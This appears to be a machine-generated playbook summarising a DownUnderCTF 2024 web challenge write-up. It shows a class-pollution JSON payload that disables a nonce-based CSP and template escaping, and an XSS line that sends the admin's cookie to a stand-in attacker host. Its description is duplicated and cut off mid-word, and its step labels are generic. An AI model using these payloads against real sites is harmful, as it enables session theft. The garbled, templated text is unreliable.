# co2v2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-885BDF582003016D`
> Repository: downunderctf/Challenges_2024_Public
> Original path: web/co2v2/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/web/co2v2/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Challenges 2024 Public
**Difficulty:** 

## Description

CO2v2 ============ In the latest iteration, the team removed the get_flag endpoint, so now it won't be possible to use the same vulnerability to exploit this challenge. Looking through the code, there are a few new elements that have been added: New CSP Policies are being used - but right now they are being protected by a "randomly" generated nonce. There is a new way to set the template environment for the application - This feature allows the admin user to set a new environment based on their new rules for autoescaping. This is an incomplete feature meant only for test environment. There is a new Report button on the index page, looks like this is meant for the administrative user to check for any errors. The cookies are not using HttpOnly so its possible to steal a cookie. Using a similar exploit from last time we need to craft a payload that does the following: Figure out a way to ge

## Concept

CO2v2 ============ In the latest iteration, the team removed the get_flag endpoint, so now it won't be possible to use the same vulnerability to exploit this challenge. Looking through the code, there are a few new elements that have been added: New CSP Policies are being used - but right now they are being protected by a "randomly" generated nonce. There is a new way to set the template environment for the application - This feature allows the admin user to set a new environment based on their new rules for autoescaping. This is an incomplete feature meant only for test environment. There is a new Report button on the index page, looks like this is meant for the administrative user to check for any errors. The cookies are not using HttpOnly so its possible to steal a cookie. Using a similar exploit from last time we need to craft a payload that does the following: Figure out a way to ge

## Objective

Reproduce the documented solution for co2v2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
# Secret used to generate a nonce to be used with the CSP policy 
SECRET_NONCE = generate_random_string()
# Use a random amount of characters to append while generating nonce value to make it more secure
RANDOM_COUNT = random.randint(32,64)

TEMPLATES_ESCAPE_ALL = True

# The generated nonce is randomized with some data at the end before hashing with the RANDOM_COUNT global variable.
def generate_nonce(data):
    nonce = SECRET_NONCE + data + generate_random_string(length=RANDOM_COUNT)
    sha256_hash = hashlib.sha256()
    sha256_hash.update(nonce.encode('utf-8'))
    hash_hex = sha256_hash.hexdigest()
    g.nonce = hash_hex
    return hash_hex

# The nonce is generated for page.
@app.before_request
def set_nonce():
    generate_nonce(request.path)

# The CSP is applied to the request
@app.after_request
def apply_csp(response):
    nonce = g.get('nonce')
    csp_policy = (
        f"default-src 'self'; "
        f"script-src 'self' 'nonce-{nonce}' https://ajax.googleapis.com; "
        f"style-src 'self' 'nonce-{nonce}' https://cdn.jsdelivr.net; "
        f"script-src-attr 'self' 'nonce-{nonce}'; " 
        f"connect-src *; "
    )
    response.headers['Content-Security-Policy'] = csp_policy
    return response

# __init__.py
app.config["SESSION_COOKIE_HTTPONLY"] = False
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
// save_feedback
{
    "title":"",
    "content":"",
    "rating":"",
    "referred":"",
   "__class__": {
        "__init__":{
            "__globals__":{
                "RANDOM_COUNT": 0,
                "SECRET_NONCE": "t",
                "TEMPLATES_ESCAPE_ALL":false
            }
        }
    }
}

// /admin/update-accepted-templates - this request will force the app to set a new template env with the escaping disabled
{
    "title":"",
    "content":"",
    "rating":"",
    "referred":"",
    "policy" : "strict"      
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
fetch("http://attacker-server/xss?cookie="+document.cookie);

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `downunderctf/Challenges_2024_Public`
- Path: `web/co2v2/solve/WRITEUP.md`
- Commit: `f2797a33d8f5851508f37e854afceedf85eee8a3`
- URL: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/web/co2v2/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
